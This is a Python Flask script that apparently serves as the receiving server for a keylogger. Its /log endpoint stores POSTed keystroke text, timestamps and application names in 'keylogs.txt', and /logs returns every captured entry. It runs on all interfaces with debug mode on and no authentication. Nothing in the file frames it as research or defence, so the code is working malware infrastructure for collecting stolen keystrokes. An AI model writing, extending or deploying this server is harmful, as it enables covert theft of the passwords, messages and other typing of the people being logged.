from flask import Flask, request, jsonify
from datetime import datetime
import os

app = Flask(__name__)

# Create log file if it doesn't exist
if not os.path.exists('keylogs.txt'):
    open('keylogs.txt', 'w').close()

@app.route('/log', methods=['POST'])
def log_keystrokes():
    try:
        text = request.form.get('text', '')
        timestamp = request.form.get('timestamp', datetime.now().isoformat())
        app = request.form.get('app', 'unknown')
        
        # Format the log entry
        log_entry = f"[{timestamp}] {app}: '{text}'\n"
        
        # Save to file
        with open('keylogs.txt', 'a', encoding='utf-8') as f:
            f.write(log_entry)
        
        print(log_entry.strip())  # Print to console
        
        return jsonify({"status": "success"}), 200
    
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/logs', methods=['GET'])
def view_logs():
    try:
        with open('keylogs.txt', 'r', encoding='utf-8') as f:
            logs = f.readlines()
        return jsonify({"logs": logs}), 200
    except Exception as e:
        return jsonify({"error": str(e)}), 500

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080, debug=True)